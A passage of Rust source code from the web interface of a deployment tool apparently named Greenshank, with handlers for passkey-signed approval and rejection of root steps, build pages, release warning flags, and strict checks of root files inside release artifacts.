                "<div class=\"actions panel unpinned\" {common} data-challenge=\"{}\"><div id=\"actBody\" tabindex=\"-1\"><button class=\"house-btn house-btn-primary w-full\" id=\"approveBtn\"{disabled}><svg class=\"i\" aria-hidden=\"true\"><use href=\"#i-token\"/></svg><span id=\"approveLabel\">Approve with passkey</span></button></div>{reject_btn}<noscript><p class=\"warn-box\">Approving needs JavaScript and your passkey: turn JavaScript on for this page.</p></noscript>{live_region}Approval window closes at {}.</div></div>",
                passkey::challenge_for(&r.statement),
                time(to)
            );
        }
        (None, false) => {
            let _ = write!(decide, "<div class=\"actions panel unpinned\" {common}><div id=\"actBody\" tabindex=\"-1\"></div>{reject_btn}{live_region}</div></div>");
        }
    }
    decide.push_str("</section>");
    let rest = std::mem::replace(&mut body, body_before);
    body.push_str(&decide);
    body.push_str(&rest);
    body.push_str("</aside></div></main>");
    page(mesh_nav(&w).await, &format!("Approve root step {id}"), "deploys", wait_n, &who(&h), &body).into_response()
}

/// What an approval view for a root step needs, as JSON (docs/root-step.md): the facts, all
/// from the statement the approver signs, the short code, the compare link, and the challenges.
/// The page itself is `root_step_page`.
async fn root_step_view(State(w): State<Web>, UrlPath(id): UrlPath<i64>) -> Response {
    let found = w
        .app
        .blocking(move |c| {
            db::expire_root_steps(c, now_ms(), crate::api::root_step_expiry_ms())?;
            let Some(r) = db::root_steps(c, Some(id), 1)?.into_iter().next() else { return Ok(None) };
            let repo = db::project(c, &r.project)?.map(|p| p.repo).unwrap_or_default();
            let last = db::last_root_commit(c, &r.project, &r.host, &r.script, r.id)?;
            let gate = db::root_step_gate(c, &r)?;
            Ok(Some((r, repo, last, db::passkeys(c)?, gate)))
        })
        .await;
    let (r, repo, last, keys, gate) = match found {
        Ok(Some(x)) => x,
        Ok(None) => return jerr(StatusCode::NOT_FOUND, "no such root step"),
        Err(e) => return jerr(StatusCode::INTERNAL_SERVER_ERROR, format!("{e:#}")),
    };
    let Ok(st) = gshank_statement::RootStep::parse(&r.statement) else { return jerr(StatusCode::INTERNAL_SERVER_ERROR, "this root step's statement can't be read") };
    noted(
        Json(json!({
            "id": r.id,
            "state": r.state,
            "outcome": r.outcome,
            "message": r.message,
            "requested_by": r.requested_by,
            "created_ms": r.created_ms,
            "after_deployment": r.after_deployment,
            // The deployment it waits for before it can be approved, or that ended so it can't be.
            "waits_for_deployment": match &gate { db::AfterDeployment::Waiting(n, _) => Some(*n), _ => None },
            "deployment_failed": match &gate { db::AfterDeployment::Ended(n, _) => Some(*n), _ => None },
            "project": st.project,
            "host": st.host,
            "commit": st.commit,
            "script": st.script,
            "args": st.args,
            "not_after": st.not_after,
            "short_code": gshank_receive::rootstep::short_code(&r.statement),
            "last_commit": last,
            "first_run": last.is_none(),
            "link": root_step_link(&repo, last.as_deref(), &st),
            "run_on_host": "sudo gshank-apply-root run",
            "statement": r.statement,
            "challenge": passkey::challenge_for(&r.statement),
            "reject_challenge": passkey::challenge_for(&root_reject_text(&r)),
            "rp_id": w.rp_id,
            "creds": keys.iter().map(|k| k.credential_id.clone()).collect::<Vec<_>>(),
        }))
        .into_response(),
        "",
    )
}

async fn root_step_state(State(w): State<Web>, UrlPath(id): UrlPath<i64>) -> Response {
    match w.app.blocking(move |c| Ok(db::root_steps(c, Some(id), 1)?.into_iter().next())).await {
        Ok(Some(r)) => {
            let host = capital(&r.host);
            let words = match (r.state.as_str(), r.outcome.as_deref()) {
                ("finished", Some("root_step_waiting")) => {
                    format!("It waits on {host}. Nothing has run: on {host}, run sudo gshank-apply-root run and type the short code from this page there.")
                }
                ("finished", Some(o)) => format!("Root step {id} {}: {}", outcome_words(o), r.message.as_deref().unwrap_or("")),
                ("sending", _) => format!("Sending to {host}…"),
                _ => "Waiting.".into(),
            };
            noted(Json(json!({ "state": r.state, "outcome": r.outcome, "words": words })).into_response(), "")
        }
        Ok(None) => jerr(StatusCode::NOT_FOUND, "no such root step"),
        Err(e) => jerr(StatusCode::INTERNAL_SERVER_ERROR, format!("{e:#}")),
    }
}

async fn approve_root_step(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>, Json(t): Json<Touch>) -> Response {
    let by = format!("web:{}", who(&h));
    let origin = w.cfg.origin.clone();
    let cred = t.credential_id.clone();
    let note = |extra: &str| format!("root step {id} with passkey {cred} {extra}");
    let done = w
        .app
        .blocking(move |c| {
            let r = db::root_steps(c, Some(id), 1)?.into_iter().next().ok_or_else(|| anyhow::anyhow!("no root step {id}"))?;
            if r.state != "waiting_approval" {
                anyhow::bail!("this root step is no longer waiting");
            }
            match db::root_step_gate(c, &r)? {
                db::AfterDeployment::Ready => {}
                db::AfterDeployment::Waiting(n, _) => anyhow::bail!("this step waits for deployment {n}: approve it once deployment {n} has deployed"),
                db::AfterDeployment::Ended(n, o) => anyhow::bail!("deployment {n} ended {o}, so this step can't be approved; reject it"),
            }
            match gshank_statement::RootStep::parse(&r.statement) {
                Ok(x) if x.not_after > now_ms() / 1000 + 30 => {}
                _ => anyhow::bail!("the approval window has closed; ask for the step again"),
            }
            // An early check; the host checks again against its own [root] keys.
            passkey::verify(&r.statement, &t.assertion(), &origin, &keys_for(c, &t.credential_id)?).map_err(|e| anyhow::anyhow!("{}", plain_reason(&e.0)))?;
            let approval = serde_json::to_string(&json!({
                "authenticator_data": t.authenticator_data,
                "client_data_json": t.client_data_json,
                "signature": t.signature,
            }))?;
            if !db::approve_root_step(c, id, &approval, &by, now_ms())? {
                anyhow::bail!("this root step changed while you were approving; reload the page");
            }
            Ok((capital(&r.host), hex(&Sha256::digest(r.statement.as_bytes()))))
        })
        .await;
    match done {
        Ok((host, sha)) => {
            let app = w.app.clone();
            tokio::task::spawn_blocking(move || crate::api::send_root_step(&app, id));
            noted(
                Json(json!({ "message": format!("Approved. Sending to {host}, which checks your passkey itself; nothing runs until you run sudo gshank-apply-root run there and type this page's short code…") }))
                    .into_response(),
                note(&format!("approved statement sha256 {sha}")),
            )
        }
        Err(e) => noted(jerr(StatusCode::BAD_REQUEST, format!("{e:#}")), note(&format!("refused: {e:#}"))),
    }
}

/// The approver says root step `id` has run on its host: it leaves Needs you. Nothing is sent; the
/// host alone decides what runs.
async fn root_step_done(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>) -> Response {
    let by = format!("web:{}", who(&h));
    match w.app.blocking(move |c| db::mark_root_step_done(c, id, &by, now_ms())).await {
        Ok(true) => noted((StatusCode::SEE_OTHER, [(header::LOCATION, format!("/r/{id}"))]).into_response(), format!("root step {id} marked as run on its host")),
        // Already run, or the host reported it first (a second tap, or a page left open): its own page says which.
        Ok(false) => (StatusCode::SEE_OTHER, [(header::LOCATION, format!("/r/{id}"))]).into_response(),
        Err(e) => plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    }
}

async fn reject_root_step(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>, Json(t): Json<Touch>) -> Response {
    let by = format!("web:{}", who(&h));
    let origin = w.cfg.origin.clone();
    let cred = t.credential_id.clone();
    let done = w
        .app
        .blocking(move |c| {
            let r = db::root_steps(c, Some(id), 1)?.into_iter().next().ok_or_else(|| anyhow::anyhow!("no root step {id}"))?;
            passkey::verify(&root_reject_text(&r), &t.assertion(), &origin, &keys_for(c, &t.credential_id)?).map_err(|e| anyhow::anyhow!("{}", plain_reason(&e.0)))?;
            if !db::reject_root_step(c, id, &by, now_ms())? {
                anyhow::bail!("this root step is no longer waiting");
            }
            Ok(())
        })
        .await;
    match done {
        Ok(()) => noted(Json(json!({ "message": format!("Rejected. Root step {id} will not be sent.") })).into_response(), format!("root step {id} rejected with passkey {cred}")),
        Err(e) => noted(jerr(StatusCode::BAD_REQUEST, format!("{e:#}")), format!("root step {id} reject refused: {e:#}")),
    }
}

async fn builds_page(State(w): State<Web>, h: HeaderMap, Query(q): Query<ProjectQuery>) -> Response {
    let (pick, names) = match project_filter(&w, &q).await {
        Ok(f) => f,
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    // The whole snapshot for the nav's badge; the builds alone are cut to the project.
    let s = match snapshot(&w, 100).await {
        Ok(s) => s,
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    let builds = match &pick {
        None => s.builds.clone(),
        Some(p) => {
            let one = std::collections::BTreeSet::from([p.clone()]);
            match w.app.blocking(move |c| db::builds_of(c, Some(&one), 100)).await {
                Ok(b) => b,
                Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
            }
        }
    };
    let (sub, empty) = match &pick {
        Some(p) => (format!("{}'s builds, newest first · <a class=\"house-link\" href=\"/builds\">all projects</a>", esc(p)), format!("No builds of {} yet.", esc(p))),
        None => ("Newest first".to_string(), "No builds yet. Agents and you start them with gshank release.".to_string()),
    };
    let mut body = format!("<main><div class=\"house-head\"><div><h1 class=\"house-title\">Builds</h1><p class=\"house-sub\">{sub}</p></div></div>");
    body.push_str(&filter_form("/builds", pick.as_deref(), &names));
    body.push_str(&listed("builds-h", "Release builds", &rows(builds.iter().map(build_row), &empty)));
    body.push_str("</main>");
    page(mesh_nav(&w).await, "Builds", "builds", waiting_n(&s), &who(&h), &body).into_response()
}

fn hash_box(artifact: &str) -> String {
    format!(
        "<li class=\"d-block\" data-hash=\"{}\"><div class=\"muted fs-13 mb-2\">Artifact</div><div class=\"hash\"></div><button class=\"linkbtn\" aria-expanded=\"false\">Show full hash</button></li>",
        esc(artifact.trim_start_matches("blake3:"))
    )
}

async fn build_page(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>) -> Response {
    let found = w.app.blocking(move |c| Ok((db::builds(c, Some(id), 1)?, db::waiting_count(c)?, db::envs(c)?))).await;
    let (b, wait, envs) = match found {
        Ok((mut b, n, e)) if !b.is_empty() => (b.remove(0), n as usize, e),
        Ok(_) => return plain(StatusCode::NOT_FOUND, "No such build."),
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    let ok = b.ok == Some(true);
    let mut body = format!(
        "<main>{}<div class=\"ap-head\"><h1>{} {} release</h1>{}<p>Commit {}, asked for by {} at {}.</p></div><div class=\"stack\">",
        crumbs("/builds", "Builds", &format!("Build {}", b.id)),
        esc(&b.project),
        mono(&b.release),
        if ok {
            status("good", "good", "Built and stored")
        } else if db::cancelled(&b) {
            status("quiet", "bad", "Cancelled before it started")
        } else if b.state == "finished" {
            status("bad", "bad", "Failed")
        } else {
            status("quiet", "wait", "Building")
        },
        mono(&b.commit),
        esc(&asker(&b.requested_by, &w.cfg.approver).to_lowercase()),
        time(b.created_ms)
    );
    if ok {
        let _ = write!(
            body,
            "<section class=\"panel\" aria-labelledby=\"art-h\"><div class=\"panel-head\"><h2 id=\"art-h\">What it built</h2></div><div class=\"panel-body\"><ul class=\"facts\" role=\"list\"><li><svg class=\"i\" aria-hidden=\"true\"><use href=\"#i-good\"/></svg><span>{}.</span></li>{}</ul></div></section>",
            match b.glibc.as_deref() {
                Some(v) => format!("Needs glibc {}", esc(v)),
                None => "Needs no glibc: its programs are statically linked".to_string(),
            },
            hash_box(b.artifact.as_deref().unwrap_or(""))
        );
        // Every file's sha256 and a download: a pin, a root copy or a Windows
        // program is checked against this, with no read of the store.
        if !b.files.is_empty() {
            let mut rows = String::new();
            for f in &b.files {
                let _ = write!(
                    rows,
                    "<li class=\"d-block\"><div class=\"file-row\"><a href=\"/b/{}/file/{}\" download>{}</a> <span class=\"muted fs-13\">{}</span></div><code class=\"sha\">{}</code></li>",
                    b.id,
                    url_path(&f.path),
                    mono(&f.path),
                    esc(&size_text(f.size)),
                    esc(&f.sha256)
                );
            }
            let _ = write!(
                body,
                "<section class=\"panel\" aria-labelledby=\"files-h\"><div class=\"panel-head\"><h2 id=\"files-h\">Files and their sha256</h2><span class=\"aside\">Whole artifact: <code class=\"sha\">{}</code></span></div><div class=\"panel-body\">{}<ul class=\"facts files\" role=\"list\">{rows}</ul></div></section>",
                esc(b.sha256.as_deref().unwrap_or("")),
                zip_button(&b)
            );
        }
        // What to do with it next: the line that installs it on each of the project's machines.
        let mine: Vec<&db::Env> = envs.iter().filter(|e| e.project == b.project).collect();
        if !mine.is_empty() {
            let mut lines = String::new();
            for e in &mine {
                let _ = write!(
                    lines,
                    "<li><span class=\"muted\">{}{}</span><code class=\"run-line\">gshank deploy {} --build {} --why &quot;&lt;what it does, in one sentence&gt;&quot;</code></li>",
                    esc(&capital(&e.host)),
                    if e.gated { ", with your passkey" } else { "" },
                    esc(&e.name),
                    b.id
                );
            }
            let _ = write!(
                body,
                "<section class=\"panel\" aria-labelledby=\"next-h\"><div class=\"panel-head\"><h2 id=\"next-h\">Install it</h2><span class=\"aside\">An agent or you, with gshank</span></div><div class=\"panel-body\"><ul class=\"next-lines\" role=\"list\">{lines}</ul></div></section>"
            );
        }
    }
    // While it runs, app.js follows /b/{id}/log and reloads the page when it finishes.
    let (live, now) = if b.state == "finished" {
        (String::new(), String::new())
    } else {
        let step = current_step(b.message.as_deref().unwrap_or(""), now_ms()).unwrap_or_else(|| "Waiting to start".into());
        (format!(" data-live-url=\"/b/{}/log\"", b.id), format!("<p class=\"panel-body b-0\">Now: <span id=\"buildNow\">{}</span></p>", esc(&step)))
    };
    let _ = write!(
        body,
        "<section class=\"panel\" aria-labelledby=\"log-h\"><div class=\"panel-head\"><h2 id=\"log-h\">Build log</h2><span class=\"aside\">Text from the build, shown as text</span></div>{now}<pre class=\"log\" tabindex=\"0\" role=\"region\" aria-labelledby=\"log-h\"{live}>{}</pre></section>",
        esc(b.message.as_deref().unwrap_or(""))
    );
    if let Some(t) = b.toolchain.as_deref().filter(|t| !t.is_empty()) {
        let _ = write!(
            body,
            "<section class=\"panel\" aria-labelledby=\"tc-h\"><div class=\"panel-head\"><h2 id=\"tc-h\">Toolchain</h2><span class=\"aside\">For rebuilding this release exactly</span></div><pre class=\"log\" tabindex=\"0\" role=\"region\" aria-labelledby=\"tc-h\">{}</pre></section>",
            esc(t)
        );
    }
    body.push_str("</div></main>");
    page(mesh_nav(&w).await, &format!("Build {id}"), "builds", wait, &who(&h), &body).into_response()
}

/// The text a rejection's passkey touch signs. It names the deployment, release and
/// artifact, not a statement, so a deploy can be rejected even when its machine can't be
/// reached. (The server checks it; nothing is sent.)
fn reject_text(d: &db::Deployment) -> String {
    format!("greenshank-reject/1\ndeployment={}\nrelease={}\nartifact={}\n", d.id, d.release, d.artifact)
}

/// Prepare the statement for a waiting gated deployment, or reuse the stored one while it is
/// still exactly right: same next sequence number, same installed release, and over five
/// minutes of window left. The target is asked at most every 15 seconds per deployment.
async fn fresh_statement(w: &Web, d: &db::Deployment, env: &db::Env) -> anyhow::Result<String> {
    let stored = d.statement.as_deref().and_then(|s| match Statement::parse(s) {
        Ok(Statement::Deploy(x)) if x.not_after > now_ms() / 1000 + 300 => Some(x),
        _ => None,
    });
    let recent = w.checked.lock().unwrap_or_else(|e| e.into_inner()).get(&d.id).filter(|(t, _)| t.elapsed() < STATUS_EVERY).map(|(_, e)| e.clone());
    match (recent, &stored) {
        (Some(Some(err)), _) => anyhow::bail!("{err} (asked the machine moments ago; reload shortly)"),
        (Some(None), Some(s)) => return Ok(Statement::Deploy(s.clone()).to_text()),
        _ => {}
    }
    // One check per deployment at a time, and few calls to machines at once.
    let Some(_busy) = Busy::take(&w.busy, (d.id, "statement")) else { anyhow::bail!("this deploy is being prepared right now; reload in a moment") };
    let _permit = w.ssh.clone().acquire_owned().await?;
    let (w2, d2, env2, stored2) = (w.clone(), d.clone(), env.clone(), stored.clone());
    let result = tokio::task::spawn_blocking(move || -> anyhow::Result<String> {
        let req = deploy::Request {
            id: d2.id,
            project: &env2.project,
            env: &env2.name,
            host: &env2.host,
            app: &env2.app,
            release: &d2.release,
            commit: &d2.commit,
            artifact: &d2.artifact,
            hotfix: d2.hotfix,
        };
        if let Some(s) = stored2 {
            let (last, current) = deploy::target_view(w2.app.transport.as_ref(), &req)?;
            if s.target_seq == last + 1 && s.from == current {
                return Ok(Statement::Deploy(s).to_text());
            }
        }
        deploy::prepare_gated(w2.app.transport.as_ref(), &w2.app.artifacts, &req)
    })
    .await?;
    let err = result.as_ref().err().map(|e| format!("{e:#}"));
    w.checked.lock().unwrap_or_else(|e| e.into_inner()).insert(d.id, (Instant::now(), err));
    let text = result?;
    let (t, id) = (text.clone(), d.id);
    w.app.blocking(move |c| db::set_prepared(c, id, &t)).await?;
    Ok(text)
}

/// The machine's whole status report — its quiet hours ride in it — asked at most every
/// `STATUS_EVERY` per env name, with the moment it was received. Any failure gives `None`
/// and is cached like an answer, so a machine that can't be reached isn't asked again on
/// every load. The database is never locked while the machine is asked.
async fn machine_status(w: &Web, env: &db::Env) -> Option<(Value, i64)> {
    let recent = w.status.lock().unwrap_or_else(|e| e.into_inner()).get(&env.name).filter(|(t, _)| t.elapsed() < STATUS_EVERY).map(|(_, s)| s.clone());
    if recent.is_some() {
        return recent.flatten();
    }
    let _permit = w.ssh.clone().acquire_owned().await.ok()?;
    let (transport, host, name) = (w.app.transport.clone(), env.host.clone(), env.name.clone());
    let r = tokio::task::spawn_blocking(move || transport.call(&host, "status", &mut std::io::empty()).ok()).await.ok().flatten().map(|status| (status, now_ms() as i64));
    w.status.lock().unwrap_or_else(|e| e.into_inner()).insert(name, (Instant::now(), r.clone()));
    r
}

/// The machine's last report (deploy-model §6, folded near the end, before Approve): what
/// it said and when, from the same status call that carries its quiet hours. The report is
/// the machine's own text: escaped, shown as text. No answer says so in the summary line
/// instead of pretending.
fn last_report(host: &str, report: Option<&(Value, i64)>) -> String {
    let h = esc(&capital(host));
    let open = "<details class=\"stmt\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>";
    match report {
        Some((v, when)) => format!(
            "{open}{}'s last report, {t}</summary><p>What {} told Greenshank, as JSON. It is the machine's own text, shown as text.</p><pre>{}</pre></details>",
            h,
            h,
            esc(&serde_json::to_string_pretty(v).unwrap_or_else(|_| "{}".into())),
            t = time(*when),
            open = open
        ),
        None => format!(
            "{open}{}'s last report: not reached just now</summary><p>Greenshank asked {} for its report in the same call it asks for its quiet hours, and got no answer, so there is nothing to show here.</p></details>",
            h, h
        ),
    }
}

/// The release's changes since what is live, worked out by the fetch user. Kept per (deployment,
/// live commit), so a new live release means new changes; failures aren't kept.
async fn release_changes(w: &Web, d: &db::Deployment, env: &db::Env, live: Option<&db::Deployment>) -> Result<Changes, String> {
    let from = live.map(|l| l.commit.clone());
    if let Some(c) = w.changes.lock().unwrap_or_else(|e| e.into_inner()).get(&(d.id, from.clone())) {
        return Ok(c.clone());
    }
    let Some(host) = w.app.host.clone() else {
        return Err("releases aren't built on this server, so changes can't be read".into());
    };
    let Some(_busy) = Busy::take(&w.busy, (d.id, "changes")) else { return Err("still being worked out; reload in a moment".into()) };
    let (id, project, to, from2) = (d.id, env.project.clone(), d.commit.clone(), from.clone());
    let r = tokio::task::spawn_blocking(move || host.changes(id, &project, from2.as_deref(), &to)).await.map_err(|e| e.to_string()).and_then(|r| r.map_err(|e| format!("{e:#}")));
    if let Ok(c) = &r {
        w.changes.lock().unwrap_or_else(|e| e.into_inner()).insert((d.id, from), c.clone());
    }
    r
}

/// Every flag that can make this approval one to think about (deploy-model §6), so the
/// page shows each real flag a line, all in one block, and says "Routine" only when none
/// apply — a flag can never sit next to "Routine".
struct Flags<'a> {
    /// Migrations declared by the release's [deploy], one per build in the range.
    migrations: Vec<String>,
    /// Notes declared by the release's [deploy], one line each.
    notes: Vec<String>,
    /// Third-party files the release fetched, each checked against its pinned sha256.
    fetch: Vec<gshank_core::FetchRecord>,
    /// A file the previous release on this machine didn't fetch, or the same file with a
    /// different checksum: a red flag (deploy-model §2, "Fetched").
    fetch_new: bool,
    root_change: bool,
    /// Replaces a tool every agent session runs (a project in [web] every_session_projects).
    replaces_tool: bool,
    /// The "same build first" gate: the other env, and its state sentence (met or not).
    gate: Option<(&'a str, String)>,
    /// The "at least build" gate: its label and state sentence (met or not).
    at_least: Option<(String, String)>,
    hotfix: bool,
    host: &'a str,
    /// The install scripts or other shipped files change.
    files_changed: bool,
    /// The changes in this release couldn't be read from the mirror.
    changes_unread: bool,
    /// The release's commit isn't on `main` in the mirror: the branches that hold it.
    off_main: Option<Vec<String>>,
}

/// The branches holding a release's commit when `main` isn't one of them; `None` when it's on
/// main or the build host didn't say.
fn off_main(c: &Result<Changes, String>) -> Option<Vec<String>> {
    match c {
        Ok(Changes { branches: Some(b), .. }) if !b.iter().any(|n| n == "main") => Some(b.clone()),
        _ => None,
    }
}

/// The flags block under the approval page's one-line summary: one line per flag that
/// applies, all in one warn-box. The lines the repo wrote (migrations, notes) are grouped
/// under a label and shown as quoted text, because the repo wrote them, not Greenshank.
fn release_flags(f: &Flags) -> String {
    let mut inner = String::new();
    if !f.migrations.is_empty() {
        // The repo wrote these, not Greenshank: a label, then the lines as quoted text.
        inner.push_str("<div class=\"m-0-0-6\"><b>Declared by the release (written by the repo):</b></div>");
        inner.push_str("<div class=\"quote\">");
        for m in &f.migrations {
            inner.push_str(&format!(
                "<div>{} <span class=\"muted\">— if it fails, rollback restores the database and loses what was written since</span></div>",
                esc(&format!("Migrates: {m}"))
            ));
        }
        inner.push_str("</div>");
    }
    // The notes' text is its own section after the diffs (deploy-model §6, line 4); a note
    // such as "resets the 20-day clean-run clock" is still a flag, so it is counted here.
    if !f.notes.is_empty() {
        let n = f.notes.len();
        inner.push_str(&format!("<div><b>The release has {n} note{}</b>: read {} below, before Approve.</div>", if n == 1 { "" } else { "s" }, if n == 1 { "it" } else { "them" }));
    }
    if f.fetch_new {
        inner.push_str("<div><b>New or changed third-party download</b>: this release fetches a file the previous release on this machine didn't, or the same file with a different checksum. Check the list below.</div>");
    }
    let plain = [
        (f.root_change, "Root change: you'll apply it on the machine with apply-root"),
        (f.replaces_tool, "Replaces a tool every agent session runs"),
        (
            f.hotfix,
            &format!(
                "Hotfix: it goes through {}'s own lock, the one it set after an unhealthy deploy. A hand-made freeze still holds. Approve it only if you mean to override that lock.",
                f.host
            ),
        ),
        (f.files_changed, "Shipped files change: the install scripts or its other shipped files, which run on the machine."),
        (f.changes_unread, "The changes in this release couldn't be read: check the commit yourself."),
    ];
    for (on, line) in plain {
        if on {
            inner.push_str(&format!("<div>{}</div>", esc(line)));
        }
    }
    if let Some(branches) = &f.off_main {
        let from =
            if branches.is_empty() { "no branch held it at the mirror's last fetch (deleted or force-pushed?)".to_string() } else { format!("built from {}", branches.join(", ")) };
        inner.push_str(&format!(
            "<div><b>Not on main</b>: this release's commit wasn't on main at the mirror's last fetch; {}. Approve it only if you mean to run a branch here.</div>",
            esc(&from)
        ));
    }
    if let Some((other, state)) = &f.gate {
        inner.push_str(&format!("<div><b>Needs the same build healthy on {}:</b> {}</div>", esc(other), esc(state)));
    }
    if let Some((label, state)) = &f.at_least {
        inner.push_str(&format!("<div><b>{}</b>: {}</div>", esc(label), esc(state)));
    }
    if inner.is_empty() {
        return format!("<div class=\"mt-10\">{}</div>", status("good", "good", "Routine: app files only."));
    }
    format!("<div class=\"warn-box mt-12\">{inner}</div>")
}

/// The project's notes (deploy-model §6, line 4): one line each, after the root-change
/// and module-file diffs and before Approve. The repo wrote them, not Greenshank, so they
/// are quoted text under a label, the way the flags block quotes its declared lines.
fn notes_section(notes: &[String]) -> String {
    if notes.is_empty() {
        return String::new();
    }
    let mut inner = String::new();
    for n in notes {
        inner.push_str(&format!("<div>{}</div>", esc(n)));
    }
    format!(
        "<section class=\"panel o3\"><div class=\"panel-head\"><h2>Notes from the release <span class=\"muted\">(written by the repo, not Greenshank)</span></h2></div><div class=\"panel-body\"><div class=\"quote\">{inner}</div></div></section>"
    )
}

/// A new or changed third-party download: this release fetches at least one file whose
/// (place in the release, url, sha256) the previous release on this machine didn't. A file
/// moved to a new place counts as new. Nothing fetched, no flag.
fn fetch_changed(live: &[gshank_core::FetchRecord], now: &[gshank_core::FetchRecord]) -> bool {
    !now.is_empty() && now.iter().any(|n| !live.iter().any(|l| l.to == n.to && l.url == n.url && l.sha256 == n.sha256))
}

/// The approval page's folded list of the release's third-party downloads: where
/// each file sits in the release, where it came from, its pinned sha256, its size, and —
/// one line per file — whether the server checked upstream's signature for it.
fn fetch_section(fetch: &[gshank_core::FetchRecord]) -> String {
    let mut rows = String::new();
    for f in fetch {
        let sig = f.signed_by.as_ref().map_or_else(|| "—".to_string(), |k| format!("signature checked ({k})"));
        let _ = write!(
            rows,
            "<tr><td class=\"mono\">{}</td><td class=\"mono\">{}</td><td class=\"mono\">{}</td><td class=\"num\">{}</td><td>{}</td></tr>",
            esc(&f.to),
            esc(&f.url),
            // For a gzip download, the signature (if any) covers the .gz, so both are shown.
            esc(&match &f.packed_sha256 {
                Some(p) => format!("{} (unpacked from .gz {p})", f.sha256),
                None => f.sha256.clone(),
            }),
            f.size,
            esc(&sig)
        );
    }
    format!(
        "<section class=\"block o2\"><details class=\"fetch\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>Third-party downloads: {} file{}, fetched at build time and checked against their pinned sha256 before use</summary><table class=\"kv mt-8\"><caption class=\"sr\">Third-party downloads</caption><thead><tr><th scope=\"col\">In the release</th><th scope=\"col\">From</th><th scope=\"col\">sha256</th><th scope=\"col\">Size</th><th scope=\"col\">Checked</th></tr></thead><tbody>{rows}</tbody></table></details></section>",
        fetch.len(),
        if fetch.len() == 1 { "" } else { "s" }
    )
}

/// A deployment's root files, read from its artifact under `artifacts/` (docs/apply-root.md
/// §3): `(dest, bytes)` in the order the release declared them. Checked the strict way
/// `package::check_root` checks — the raw path of every entry decides, so no `./` names and
/// nothing listed twice, and each file's sha256 is what the release declared — but the
/// release's own `release.json` is read from it, since the page doesn't hold the build.
/// A `root` list that is absent means the release has no root files.
fn root_files(artifact: &Path) -> anyhow::Result<Vec<(String, Vec<u8>)>> {
    const MAX_UNPACKED: u64 = 4 << 30;
    // Streamed from the file: an artifact can be over a gigabyte.
    let f = std::fs::File::open(artifact).with_context(|| format!("{} is not on this server", artifact.display()))?;
    let dec = zstd::Decoder::new(f).context("the artifact is not zstd")?;
    let mut ar = tar::Archive::new(dec.take(MAX_UNPACKED));
    let mut seen = BTreeSet::new();
    let mut declared: Option<Vec<crate::package::RootEntry>> = None;
    let mut files: BTreeMap<usize, Vec<u8>> = BTreeMap::new();
    for e in ar.entries().context("the artifact is not a tar")? {
        let e = e.context("bad tar entry")?;
        // The raw path string decides: `path()` would tidy a `./` away.
        let path = std::str::from_utf8(&e.path_bytes()).context("a path in the artifact is not UTF-8")?.to_string();
        if path.starts_with("./") {
            anyhow::bail!("the artifact has an entry spelled {path:?}");
        }
        if path != ".gshank" && !path.starts_with(".gshank/") {
            continue;
        }
        if !seen.insert(path.clone()) {
            anyhow::bail!("the artifact lists {path} twice");
        }
        if !e.header().entry_type().is_file() {
            anyhow::bail!("the artifact holds something that isn't a regular file at {path}");
        }
        let mut data = Vec::new();
        e.take(gshank_core::rootfile::MAX_ROOT_FILE as u64 + 1).read_to_end(&mut data)?;
        if path == crate::package::DECLARED {
            let v: Value = serde_json::from_slice(&data).context("release.json is not JSON")?;
            let root = match v.get("root") {
                None | Some(Value::Null) => Vec::new(),
                Some(l) => serde_json::from_value(l.clone()).context("release.json's root list")?,
            };
            declared = Some(root);
        } else if let Some(rest) = path.strip_prefix(".gshank/root/") {
            let n: usize = rest.parse().with_context(|| format!("the artifact holds {path}, which the release does not declare"))?;
            files.insert(n, data);
        } else {
            anyhow::bail!("the artifact holds {path}, which the release does not declare");
        }
    }
    let root = declared.ok_or_else(|| anyhow::anyhow!("the artifact lacks .gshank/release.json"))?;
    for n in files.keys() {
        if *n >= root.len() {
            anyhow::bail!("the artifact holds {} under .gshank/, which the release does not declare", crate::package::root_path(*n));
        }
    }
    let mut out = Vec::with_capacity(root.len());
    for (n, r) in root.iter().enumerate() {
        if out.iter().any(|(d, _)| d == &r.dest) {
            anyhow::bail!("the release lists {} twice", r.dest);
        }
        let data = files.get(&n).ok_or_else(|| anyhow::anyhow!("the artifact lacks {}", crate::package::root_path(n)))?;
        let got = hex(&Sha256::digest(data));
        if got != r.sha256 {
            anyhow::bail!("the sha256 of {} in the artifact is not what the release declared", r.dest);
        }
        out.push((r.dest.clone(), data.clone()));
    }
    Ok(out)
}

/// A line of a root file's diff for the page: `' '` (both), `'-'` (live only), `'+'` (new
/// only) or `'.'` (elided lines, one per elided run).
fn root_diff<'a>(new: &'a str, live: Option<&'a str>) -> Vec<(char, &'a str)> {
    let d = gshank_receive::applyroot::line_diff(live.unwrap_or(""), new);
    let n = d.len();
    let mut out = Vec::new();
    let mut skipped = false;
    for (i, l) in d.iter().enumerate() {
        let near_change = d[i.saturating_sub(3)..(i + 4).min(n)].iter().any(|(c, _)| *c != ' '); // 3 lines of context
        if !near_change {
            if !skipped {
                out.push(('.', "…"));
                skipped = true;
            }
            continue;
        }
        skipped = false;
        out.push(*l);
    }
    out
}

/// One root file's diff, every line escaped: first `escape_line` (the shared escaping,
/// which can't be mistaken for an escape that wasn't there), then HTML.
fn root_diff_html(diff: &[(char, &str)]) -> String {
    let mut o = String::from("<div class=\"diff\"><pre>");
    for (c, l) in diff {
        let text = esc(&gshank_core::rootfile::escape_line(l.as_bytes()));
        let (cls, sign) = match c {
            '+' => (" add", "+"),
            '-' => (" del", "−"),
            '.' => ("", "·"),
            _ => ("", " "),
        };
        let _ = write!(o, "<span class=\"ln{cls}\" data-s=\"{sign}\">{text}</span>");
    }
    o.push_str("</pre></div>");
    o
}

/// The approval page's root files (docs/apply-root.md §3): never folded, each file's
